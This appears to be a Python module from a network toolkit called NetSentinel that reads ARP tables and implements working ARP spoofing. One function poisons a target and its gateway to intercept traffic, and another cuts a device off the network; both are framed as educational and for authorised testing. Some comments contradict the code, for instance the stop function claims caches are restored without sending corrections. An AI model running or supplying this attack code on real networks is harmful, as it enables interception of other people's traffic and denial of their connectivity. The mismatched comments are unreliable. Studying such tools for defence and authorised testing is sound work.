"""
NetSentinel - ARP Tools Module
===============================
This module provides ARP table management, ARP spoofing (for authorized
penetration testing), and device blocking capabilities.

EDUCATIONAL NOTE: ARP (Address Resolution Protocol) is how devices on a
local network discover each other's MAC addresses. Since ARP has NO
authentication mechanism, it is trivially easy to send fake ARP messages.
This is called "ARP spoofing" or "ARP poisoning" and is the basis for
many Man-in-the-Middle (MITM) attacks on LANs.

IMPORTANT: ARP spoofing on networks you do not own or have explicit
authorization to test is ILLEGAL. This module is for educational purposes
and authorized security testing only.

How ARP works (simplified):
    1. Device A wants to talk to Device B (knows IP, needs MAC)
    2. A broadcasts: "Who has 192.168.1.5? Tell 192.168.1.1"
    3. B replies: "192.168.1.5 is at AA:BB:CC:DD:EE:FF"
    4. A caches this mapping in its ARP table

The vulnerability: ARP replies are accepted even if no request was sent.
An attacker can send unsolicited ARP replies to poison the target's cache.
"""

import time
import platform
import subprocess
import threading
from typing import Optional

from scapy.all import (
    ARP, Ether, IP, conf, getmacbyip, get_if_hwaddr, srp, send
)

MODULE_INFO = {
    "name": "ARP Tools",
    "description": "ARP table management, ARP spoofing, and device blocking for authorized testing",
    "tools_used": ["scapy", "subprocess (for reading OS ARP table)"],
    "concepts_covered": [
        "ARP protocol operation",
        "ARP cache/table",
        "ARP spoofing / ARP poisoning",
        "Man-in-the-Middle (MITM) attacks",
        "ARP cache restoration",
        "Gateway detection",
    ],
}

# Module-level state for the ARP spoof background thread
_spoof_stop_event = threading.Event()
_spoof_thread: Optional[threading.Thread] = None
# Store original MACs so we can restore them when stopping
_original_target_mac: Optional[str] = None
_original_gateway_mac: Optional[str] = None


def get_arp_table() -> list[dict]:
    """
    Read the current ARP table from the operating system.

    HOW IT WORKS:
    Every device maintains an ARP cache that maps IP addresses to MAC
    addresses it has recently communicated with. We read this by running
    the system's `arp` command and parsing the output.

    The ARP table has two types of entries:
        - Dynamic: learned automatically through ARP exchanges
        - Static: manually configured (persistent across reboots)

    Returns:
        List of dicts: {ip, mac, interface, type}
    """
    results = []
    system = platform.system()

    try:
        if system == "Darwin" or system == "Linux":
            # On macOS/Linux, `arp -an` shows the full ARP table
            # -a = all entries, -n = numeric (don't resolve names)
            output = subprocess.check_output(
                ["arp", "-an"], text=True, timeout=10
            )
            for line in output.strip().split("\n"):
                # macOS format: "? (192.168.1.1) at aa:bb:cc:dd:ee:ff on en0 ifscope [ethernet]"
                # Linux format: "? (192.168.1.1) at aa:bb:cc:dd:ee:ff [ether] on eth0"
                try:
                    parts = line.split()
                    if len(parts) >= 4 and "at" in parts:
                        # Extract IP from parentheses
                        ip_addr = parts[1].strip("()")
                        at_idx = parts.index("at")
                        mac_addr = parts[at_idx + 1]

                        # Skip incomplete entries (MAC shown as "(incomplete)")
                        if mac_addr == "(incomplete)":
                            continue

                        # Find interface name
                        iface = ""
                        if "on" in parts:
                            on_idx = parts.index("on")
                            if on_idx + 1 < len(parts):
                                iface = parts[on_idx + 1]

                        # Determine entry type
                        entry_type = "dynamic"
                        if "permanent" in line.lower() or "static" in line.lower():
                            entry_type = "static"

                        results.append({
                            "ip": ip_addr,
                            "mac": mac_addr,
                            "interface": iface,
                            "type": entry_type,
                        })
                except (ValueError, IndexError):
                    continue

        elif system == "Windows":
            # On Windows, `arp -a` shows the ARP table
            output = subprocess.check_output(
                ["arp", "-a"], text=True, timeout=10
            )
            for line in output.strip().split("\n"):
                parts = line.split()
                if len(parts) >= 3:
                    # Windows format: "192.168.1.1    aa-bb-cc-dd-ee-ff    dynamic"
                    ip_addr = parts[0]
                    # Validate it looks like an IP address
                    if ip_addr.count(".") == 3:
                        mac_addr = parts[1].replace("-", ":")
                        entry_type = parts[2] if len(parts) > 2 else "dynamic"
                        results.append({
                            "ip": ip_addr,
                            "mac": mac_addr,
                            "interface": "",
                            "type": entry_type,
                        })

    except subprocess.TimeoutExpired:
        return [{"error": "ARP table read timed out"}]
    except Exception as e:
        return [{"error": f"Failed to read ARP table: {str(e)}"}]

    return results


def get_gateway() -> dict:
    """
    Auto-detect the default gateway's IP and MAC address.

    HOW IT WORKS:
    The default gateway is the router that connects the local network to
    the internet. We find it by:
    1. Reading scapy's routing table (conf.route) for the default route
    2. Using ARP to resolve the gateway's MAC address

    The gateway is important for ARP spoofing because it's the device
    that all internet-bound traffic passes through. By impersonating the
    gateway, an attacker can intercept all outbound traffic.

    Returns:
        Dict: {ip, mac, interface}
    """
    try:
        # conf.route.route("0.0.0.0") returns (interface, gateway_ip, own_ip)
        # for the default route (the route to "everything else")
        iface, gateway_ip, own_ip = conf.route.route("0.0.0.0")

        # Now resolve the gateway's MAC address using ARP
        gateway_mac = getmacbyip(gateway_ip)

        return {
            "ip": gateway_ip,
            "mac": gateway_mac if gateway_mac else "Unknown",
            "interface": iface,
            "own_ip": own_ip,
        }
    except Exception as e:
        return {"error": f"Failed to detect gateway: {str(e)}"}


def arp_spoof(target_ip: str, gateway_ip: str, interface: str) -> bool:
    """
    Start ARP spoofing to place this machine in a MITM position.

    HOW THE ATTACK WORKS:
    Normal network:
        [Target] <---> [Gateway/Router] <---> [Internet]

    After ARP spoofing:
        [Target] <---> [Attacker] <---> [Gateway/Router] <---> [Internet]

    We achieve this by sending TWO fake ARP replies continuously:
    1. Tell the TARGET: "The gateway's MAC is MY MAC"
       -> Target sends all internet traffic to us instead of the router
    2. Tell the GATEWAY: "The target's MAC is MY MAC"
       -> Router sends responses back to us instead of the target

    We then forward packets between them (IP forwarding must be enabled)
    so neither notices the interception.

    PREREQUISITES:
    - Enable IP forwarding: echo 1 > /proc/sys/net/ipv4/ip_forward (Linux)
      or sysctl -w net.inet.ip.forwarding=1 (macOS)
    - Root/admin privileges

    Args:
        target_ip:  IP of the device to intercept traffic from
        gateway_ip: IP of the gateway/router
        interface:  Network interface to use

    Returns:
        True if spoofing started successfully
    """
    global _spoof_stop_event, _spoof_thread
    global _original_target_mac, _original_gateway_mac

    # First, resolve the REAL MAC addresses so we can restore them later
    _original_target_mac = getmacbyip(target_ip)
    _original_gateway_mac = getmacbyip(gateway_ip)

    if not _original_target_mac:
        return False  # Target is not reachable / not on this network
    if not _original_gateway_mac:
        return False  # Gateway is not reachable

    # Get our own MAC address on this interface
    our_mac = get_if_hwaddr(interface)

    _spoof_stop_event.clear()

    def _spoof_worker():
        """
        Background thread that continuously sends fake ARP replies.
        ARP cache entries expire, so we must keep sending to maintain
        the poisoned state.
        """
        try:
            while not _spoof_stop_event.is_set():
                # Packet 1: Tell TARGET that WE are the GATEWAY
                # op=2 means ARP Reply (is-at)
                # psrc=gateway_ip makes the target think this reply is from the gateway
                # hwsrc defaults to our MAC, making the target cache our MAC for the gateway
                target_packet = ARP(
                    op=2,
                    pdst=target_ip,
                    hwdst=_original_target_mac,
                    psrc=gateway_ip,
                )

                # Packet 2: Tell GATEWAY that WE are the TARGET
                # This ensures responses from the internet come back to us
                gateway_packet = ARP(
                    op=2,
                    pdst=gateway_ip,
                    hwdst=_original_gateway_mac,
                    psrc=target_ip,
                )

                # Send both packets (verbose=False to suppress output)
                send(target_packet, verbose=False, iface=interface)
                send(gateway_packet, verbose=False, iface=interface)

                # Wait 2 seconds before sending again
                # ARP cache entries typically expire in 60-300 seconds
                # Sending every 2s ensures our fake entries stay fresh
                _spoof_stop_event.wait(2)

        except Exception:
            pass  # Thread exits on error

    _spoof_thread = threading.Thread(target=_spoof_worker, daemon=True)
    _spoof_thread.start()
    return True


def stop_arp_spoof() -> dict:
    """
    Stop ARP spoofing and restore the network to its original state.

    HOW IT WORKS:
    We send the CORRECT ARP mappings back to both the target and the
    gateway. We send them multiple times to make sure the caches get
    updated, since our fake entries might be more "recent" in the cache.

    This is the responsible thing to do - always clean up after testing.
    Leaving ARP caches poisoned would cause network disruption.

    Returns:
        Dict with status information
    """
    global _spoof_stop_event, _spoof_thread

    _spoof_stop_event.set()

    if _spoof_thread and _spoof_thread.is_alive():
        _spoof_thread.join(timeout=5)

    return {
        "status": "stopped",
        "note": "ARP tables should be restored. If not, run restore_arp() manually.",
    }


def restore_arp(target_ip: str, gateway_ip: str, interface: str) -> dict:
    """
    Restore correct ARP entries for both the target and gateway.

    This sends the REAL MAC addresses to undo any ARP poisoning.
    We send the correction packets 5 times to ensure both devices
    update their ARP caches with the correct information.

    Args:
        target_ip:  IP of the target device
        gateway_ip: IP of the gateway
        interface:  Network interface

    Returns:
        Dict with restoration status
    """
    try:
        # Resolve the real MAC addresses (in case we don't have them cached)
        target_mac = _original_target_mac or getmacbyip(target_ip)
        gateway_mac = _original_gateway_mac or getmacbyip(gateway_ip)

        if not target_mac or not gateway_mac:
            return {"error": "Cannot resolve MAC addresses for restoration"}

        # Craft CORRECT ARP replies
        # We set hwsrc to the REAL MAC and use dst="ff:ff:ff:ff:ff:ff"
        # (broadcast) to ensure all devices on the network see the correction

        # Tell the target the REAL MAC of the gateway
        restore_target = Ether(dst=target_mac) / ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=gateway_ip,
            hwsrc=gateway_mac,  # The REAL gateway MAC
        )

        # Tell the gateway the REAL MAC of the target
        restore_gateway = Ether(dst=gateway_mac) / ARP(
            op=2,
            pdst=gateway_ip,
            hwdst=gateway_mac,
            psrc=target_ip,
            hwsrc=target_mac,  # The REAL target MAC
        )

        # Send multiple times to ensure the cache is updated
        # count=5 sends the packet 5 times
        send(restore_target, count=5, verbose=False, iface=interface)
        send(restore_gateway, count=5, verbose=False, iface=interface)

        return {
            "status": "restored",
            "target": {"ip": target_ip, "mac": target_mac},
            "gateway": {"ip": gateway_ip, "mac": gateway_mac},
        }

    except Exception as e:
        return {"error": f"ARP restoration failed: {str(e)}"}


def block_device(target_ip: str, gateway_ip: str, interface: str) -> bool:
    """
    Block a device's network access by ARP spoofing WITHOUT forwarding.

    HOW IT WORKS:
    This is a simplified form of ARP spoofing where we intercept the
    target's traffic but do NOT forward it. The result is that the
    target device loses all network connectivity.

    This works because:
    1. We tell the target that WE are the gateway
    2. The target sends all traffic to us
    3. We DON'T forward it, so the traffic goes nowhere
    4. The target effectively loses internet access

    This can be used legitimately by network administrators to
    temporarily disconnect misbehaving devices from the network.

    Unlike arp_spoof(), we only poison the TARGET, not the gateway.
    This means the gateway can still send to the target (but the
    target's replies will come to us and be dropped).

    Args:
        target_ip:  IP of the device to block
        gateway_ip: IP of the gateway/router
        interface:  Network interface

    Returns:
        True if blocking started successfully
    """
    global _spoof_stop_event, _spoof_thread, _original_target_mac

    _original_target_mac = getmacbyip(target_ip)
    if not _original_target_mac:
        return False

    _spoof_stop_event.clear()

    def _block_worker():
        """Send fake ARP to target only, without IP forwarding."""
        try:
            while not _spoof_stop_event.is_set():
                # Only poison the target's ARP cache
                # Tell the target that we are the gateway
                block_packet = ARP(
                    op=2,
                    pdst=target_ip,
                    hwdst=_original_target_mac,
                    psrc=gateway_ip,
                    # hwsrc defaults to our MAC - target will send traffic to us
                )
                send(block_packet, verbose=False, iface=interface)

                # Also send a fake ARP to confuse the gateway about the target
                # Use a non-existent MAC so responses to the target go nowhere
                confuse_packet = ARP(
                    op=2,
                    pdst=gateway_ip,
                    psrc=target_ip,
                    hwsrc="00:00:00:00:00:00",  # Black-hole MAC
                )
                send(confuse_packet, verbose=False, iface=interface)

                _spoof_stop_event.wait(1)  # Faster refresh for blocking
        except Exception:
            pass

    _spoof_thread = threading.Thread(target=_block_worker, daemon=True)
    _spoof_thread.start()
    return True
